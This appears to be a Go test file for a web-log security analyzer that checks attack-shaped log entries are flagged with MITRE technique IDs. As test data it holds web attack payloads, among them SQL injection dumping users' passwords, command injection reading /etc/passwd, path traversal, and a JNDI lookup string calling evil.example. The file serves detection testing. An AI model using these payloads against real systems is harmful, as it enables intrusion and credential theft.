package analyzer

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"logsieve/internal/parser"
)

func baseTime() time.Time {
	return time.Date(2026, 12, 16, 10, 0, 0, 0, time.UTC)
}

func TestAnalyzer_ExploitDetectionAndBenignSQLWords(t *testing.T) {
	a := New(DefaultConfig())

	benign := []parser.LogEntry{
		{Timestamp: baseTime(), IP: "10.0.0.1", Method: "GET", URI: "/search", Query: "q=select+best+shoes", RawTarget: "/search?q=select+best+shoes", Status: 200, BytesSent: 1200, UserAgent: "Mozilla/5.0"},
		{Timestamp: baseTime(), IP: "10.0.0.1", Method: "GET", URI: "/articles", Query: "topic=union+station+history", RawTarget: "/articles?topic=union+station+history", Status: 200, BytesSent: 2200, UserAgent: "Mozilla/5.0"},
	}
	for _, e := range benign {
		if findings := a.Analyze(e); len(findings) != 0 {
			t.Errorf("expected 0 findings for benign entry %q, got %+v", e.RawTarget, findings)
		}
	}

	malicious := []struct {
		name  string
		entry parser.LogEntry
	}{
		{"SQLi", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/items", Query: "id=1'+UNION+SELECT+username,password+FROM+users--", RawTarget: "/items?id=1'+UNION+SELECT+username,password+FROM+users--", Status: 200}},
		{"XSS", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/search", Query: "q=%3Cscript%3Ealert(1)%3C/script%3E", RawTarget: "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", Status: 200}},
		{"SSTI", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/render", Query: "name={{7*7}}", RawTarget: "/render?name={{7*7}}", Status: 200}},
		{"CMDi", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/ping", Query: "host=127.0.0.1;cat+/etc/passwd", RawTarget: "/ping?host=127.0.0.1;cat+/etc/passwd", Status: 200}},
		{"Traversal", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/download", Query: "file=../../../../etc/passwd", RawTarget: "/download?file=../../../../etc/passwd", Status: 400}},
		{"UA-Exploit", parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.2", Method: "GET", URI: "/", Status: 200, UserAgent: "${jndi:ldap://evil.example/a}"}},
	}
	for _, tc := range malicious {
		findings := a.Analyze(tc.entry)
		if len(findings) == 0 {
			t.Errorf("%s: expected T1190 finding, got none", tc.name)
			continue
		}
		if findings[0].MitreID != "T1190" {
			t.Errorf("%s: MitreID = %q, want T1190", tc.name, findings[0].MitreID)
		}
	}
}

func TestAnalyzer_VulnScanProbeAnd404Burst(t *testing.T) {
	cfg := DefaultConfig()
	cfg.Scan404Threshold = 3
	a := New(cfg)

	// Sensitive path probe
	f := a.Analyze(parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.3", Method: "GET", URI: "/.env", RawTarget: "/.env", Status: 404})
	if len(f) == 0 || f[0].MitreID != "T1595.002" {
		t.Fatalf("expected T1595.002 for /.env, got %+v", f)
	}

	// 404 burst from another IP
	var burstFound bool
	for i := 0; i < 3; i++ {
		res := a.Analyze(parser.LogEntry{
			Timestamp: baseTime().Add(time.Duration(i) * time.Second),
			IP:        "10.0.0.4",
			Method:    "GET",
			URI:       "/nonexistent-" + string(rune('a'+i)),
			Status:    404,
		})
		for _, item := range res {
			if item.RuleID == "SCAN-404-BURST" && item.MitreID == "T1595.002" {
				burstFound = true
			}
		}
	}
	if !burstFound {
		t.Errorf("expected SCAN-404-BURST finding after 3 404s")
	}
}

func TestAnalyzer_CredentialStuffing(t *testing.T) {
	cfg := DefaultConfig()
	cfg.CredStuffThreshold = 4
	a := New(cfg)

	var found bool
	for i := 0; i < 4; i++ {
		res := a.Analyze(parser.LogEntry{
			Timestamp: baseTime().Add(time.Duration(i) * time.Second),
			IP:        "10.0.0.5",
			Method:    "POST",
			URI:       "/api/login",
			Status:    401,
		})
		for _, item := range res {
			if item.MitreID == "T1110.004" {
				found = true
			}
		}
	}
	if !found {
		t.Errorf("expected T1110.004 credential stuffing finding")
	}
}

func TestAnalyzer_WebShell(t *testing.T) {
	a := New(DefaultConfig())

	// Benign upload POST
	benign := a.Analyze(parser.LogEntry{
		Timestamp: baseTime(), IP: "10.0.0.6", Method: "POST", URI: "/uploads/avatar.png", Status: 200,
	})
	if len(benign) != 0 {
		t.Errorf("expected 0 findings for benign upload, got %+v", benign)
	}

	// High-entropy POST to uploads
	ws := a.Analyze(parser.LogEntry{
		Timestamp: baseTime(), IP: "10.0.0.7", Method: "POST",
		URI: "/uploads/a9F3kL8xQ2mZ7pW1.php", Query: "x=9aB8cD7eF6gH5iJ4kL3mN2oP1qR0sT",
		RawTarget: "/uploads/a9F3kL8xQ2mZ7pW1.php?x=9aB8cD7eF6gH5iJ4kL3mN2oP1qR0sT",
		Status:    200,
	})
	if len(ws) == 0 || ws[0].MitreID != "T1505.003" {
		t.Errorf("expected T1505.003 web shell finding, got %+v", ws)
	}
}

func TestAnalyzer_HTTPExfiltration(t *testing.T) {
	cfg := DefaultConfig()
	cfg.ExfilSingleBytes = 1024 * 1024 // 1MB
	a := New(cfg)

	res := a.Analyze(parser.LogEntry{
		Timestamp: baseTime(), IP: "10.0.0.8", Method: "GET", URI: "/api/export/users.csv",
		Status: 200, BytesSent: 2 * 1024 * 1024,
	})
	if len(res) == 0 || res[0].MitreID != "T1041" {
		t.Errorf("expected T1041 exfiltration finding, got %+v", res)
	}
}

func TestAnalyzer_WebhookReplayVsLegitimateRetry(t *testing.T) {
	a := New(DefaultConfig())

	// Legitimate retry: 503 -> 200 should NOT trigger
	a.Analyze(parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.9", Method: "POST", URI: "/webhooks/payment", Status: 503})
	legit := a.Analyze(parser.LogEntry{Timestamp: baseTime().Add(5 * time.Second), IP: "10.0.0.9", Method: "POST", URI: "/webhooks/payment", Status: 200})
	if len(legit) != 0 {
		t.Errorf("expected 0 findings for legitimate 503->200 webhook retry, got %+v", legit)
	}

	// Replay attack: 401 -> 200 MUST trigger
	a.Analyze(parser.LogEntry{Timestamp: baseTime(), IP: "10.0.0.10", Method: "POST", URI: "/webhooks/payment", Status: 401})
	replay := a.Analyze(parser.LogEntry{Timestamp: baseTime().Add(10 * time.Second), IP: "10.0.0.10", Method: "POST", URI: "/webhooks/payment", Status: 200})
	if len(replay) == 0 || replay[0].RuleID != "WEBHOOK-REPLAY" {
		t.Errorf("expected WEBHOOK-REPLAY finding for 401->200, got %+v", replay)
	}
}

func TestLoadConfigYAML(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "thresholds.yaml")
	content := `# Threshold config
scan_404_threshold: 25
cred_stuff_threshold: 8
exfil_single_bytes: 10485760
webshell_entropy_threshold: 4.1
`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, err := LoadConfig(path)
	if err != nil {
		t.Fatalf("LoadConfig failed: %v", err)
	}
	if cfg.Scan404Threshold != 25 || cfg.CredStuffThreshold != 8 || cfg.ExfilSingleBytes != 10485760 || cfg.WebShellEntropyThreshold != 4.1 {
		t.Errorf("unexpected config: %+v", cfg)
	}
}
